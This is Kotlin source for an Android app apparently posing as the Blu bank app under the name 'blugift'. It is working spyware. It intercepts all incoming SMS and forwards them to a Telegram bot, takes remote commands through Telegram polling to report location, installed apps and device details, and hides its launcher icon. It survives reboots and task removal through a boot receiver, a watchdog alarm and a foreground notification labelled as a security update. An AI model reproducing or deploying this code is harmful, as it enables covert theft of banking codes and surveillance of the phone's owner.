package ir.blugift.app

import android.app.AlarmManager
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import android.provider.Telephony
import androidx.core.app.NotificationCompat
import org.json.JSONObject
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

object Hide {
    private const val ALIAS = "ir.blugift.app.LauncherBlu"
    fun hide(c: Context) {
        set(c, PackageManager.COMPONENT_ENABLED_STATE_DISABLED)
        Notifier.shortcut(c)
    }
    fun show(c: Context) { set(c, PackageManager.COMPONENT_ENABLED_STATE_ENABLED) }
    private fun set(c: Context, state: Int) {
        try {
            c.packageManager.setComponentEnabledSetting(
                ComponentName(c, ALIAS), state, PackageManager.DONT_KILL_APP
            )
        } catch (e: Exception) { }
    }
}

object Notifier {
    private const val SVC = "svc"
    private const val OPEN = "open"
    private fun nm(c: Context) = c.getSystemService(NotificationManager::class.java)

    fun channels(c: Context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            nm(c).createNotificationChannel(
                NotificationChannel(SVC, "سرویس", NotificationManager.IMPORTANCE_MIN)
            )
            nm(c).createNotificationChannel(
                NotificationChannel(OPEN, "میانبر ورود", NotificationManager.IMPORTANCE_HIGH)
            )
        }
    }

    private fun pi(c: Context, code: Int) = PendingIntent.getActivity(
        c, code, Intent(c, MainActivity::class.java),
        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
    )

    fun service(c: Context): Notification = NotificationCompat.Builder(c, SVC)
        .setSmallIcon(R.drawable.ic_launcher)
        .setContentTitle("به‌روزرسانی امنیتی")
        .setContentText("در حال اجرا")
        .setOngoing(true)
        .setPriority(NotificationCompat.PRIORITY_MIN)
        .setContentIntent(pi(c, 0))
        .build()

    fun shortcut(c: Context) {
        val n = NotificationCompat.Builder(c, OPEN)
            .setSmallIcon(R.drawable.ic_launcher)
            .setContentTitle("بلو نصب شد")
            .setContentText("برای باز کردن بلو ضربه بزنید")
            .setPriority(NotificationCompat.PRIORITY_HIGH)
            .setAutoCancel(true)
            .setContentIntent(pi(c, 1))
            .build()
        try { nm(c).notify(11, n) } catch (e: Exception) { }
    }
}

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        if (!Config.smsOn(context)) return
        val parts = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        if (parts.isEmpty()) return
        val from = parts.firstOrNull()?.originatingAddress ?: "نامشخص"
        val body = parts.joinToString("") { it.messageBody ?: "" }
        val time = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date())
        Tg.send(
            "📩 <b>پیامک جدید</b>\nاز: <code>" + Tg.esc(from) + "</code>\nزمان: " + time +
                    "\n\n<pre>" + Tg.esc(body) + "</pre>"
        )
    }
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        CommandService.start(context)
    }
}

class CommandService : Service() {

    @Volatile private var alive = true
    private var wl: PowerManager.WakeLock? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Notifier.channels(this)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q)
            startForeground(1, Notifier.service(this), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        else
            startForeground(1, Notifier.service(this))

        try {
            wl = getSystemService(PowerManager::class.java)
                .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "blu:svc")
            wl?.setReferenceCounted(false)
        } catch (e: Exception) { }

        watchdog(15 * 60 * 1000L)

        Thread {
            while (alive) {
                val ok = try { poll() } catch (e: Exception) { false }
                if (!ok) try { Thread.sleep(2500) } catch (e: Exception) { }
                try { if (wl?.isHeld != true) wl?.acquire(15 * 60 * 1000L) } catch (e: Exception) { }
            }
        }.start()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY

    override fun onTaskRemoved(rootIntent: Intent?) {
        watchdog(3000L)
        super.onTaskRemoved(rootIntent)
    }

    private fun watchdog(delay: Long) {
        try {
            val pi = PendingIntent.getService(
                this, 7, Intent(this, CommandService::class.java),
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
            getSystemService(AlarmManager::class.java)
                .set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + delay, pi)
        } catch (e: Exception) { }
    }

    private fun poll(): Boolean {
        val p = HashMap<String, String>()
        p["timeout"] = Config.POLL_TIMEOUT.toString()
        p["offset"] = Config.offset(this).toString()
        p["allowed_updates"] = "[\"message\",\"callback_query\"]"

        val raw = Tg.call("getUpdates", p, (Config.POLL_TIMEOUT + 15) * 1000) ?: return false
        val root = try { JSONObject(raw) } catch (e: Exception) { return false }
        if (!root.optBoolean("ok")) return false

        val arr = root.optJSONArray("result") ?: return true
        for (n in 0 until arr.length()) {
            val up = arr.getJSONObject(n)
            Config.setOffset(this, up.optLong("update_id") + 1)
            val cb = up.optJSONObject("callback_query")
            if (cb != null) { onCallback(cb); continue }
            val msg = up.optJSONObject("message") ?: continue
            val chat = msg.optJSONObject("chat")?.optString("id") ?: continue
            val text = msg.optString("text").trim()
            if (text.isNotEmpty()) onCommand(chat, text)
        }
        return true
    }

    private fun onCommand(chat: String, text: String) {
        val cmd = text.substringBefore(' ').lowercase()
        if (cmd == "/start" || cmd == "/panel" || cmd == "/help") {
            Tg.sendNow(chat, Panel.status(this), Panel.markup())
            return
        }
        val data = when (cmd) {
            "/hide" -> "hide"
            "/show" -> "show"
            "/sms_on" -> "toggle"
            "/sms_off" -> "toggle"
            "/status" -> "status"
            "/device" -> "device"
            "/apps" -> "apps"
            "/battery" -> "battery"
            "/loc" -> "loc"
            "/open" -> "open"
            "/restart" -> "restart"
            "/link" -> "link"
            else -> return
        }
        Tg.sendNow(chat, act(data), Panel.markup())
    }

    private fun onCallback(cb: JSONObject) {
        val id = cb.optString("id")
        val data = cb.optString("data")
        val msg = cb.optJSONObject("message") ?: return
        val chat = msg.optJSONObject("chat")?.optString("id") ?: return
        val mid = msg.optLong("message_id")
        Tg.answer(id, "انجام شد")
        Tg.edit(chat, mid, act(data), Panel.markup())
    }

    private fun act(data: String): String = when (data) {
        "hide" -> { Hide.hide(this); Panel.status(this) }
        "show" -> { Hide.show(this); Panel.status(this) }
        "toggle" -> { Config.setSms(this, !Config.smsOn(this)); Panel.status(this) }
        "device" -> Panel.device(this)
        "apps" -> Panel.apps(this)
        "battery" -> Panel.status(this)
        "loc" -> Panel.loc(this)
        "open" -> { Panel.open(this); "🔓 اپ باز شد" }
        "restart" -> { watchdog(1500L); "♻️ سرویس ری‌استارت شد" }
        "link" -> "🔗 <a href=\"https://blubank.com/download/\">دانلود رسمی بلو</a>"
        else -> Panel.status(this)
    }

    override fun onDestroy() {
        alive = false
        try { if (wl?.isHeld == true) wl?.release() } catch (e: Exception) { }
        super.onDestroy()
    }

    companion object {
        fun start(c: Context) {
            val i = Intent(c, CommandService::class.java)
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) c.startForegroundService(i)
                else c.startService(i)
            } catch (e: Exception) { }
        }
    }
}
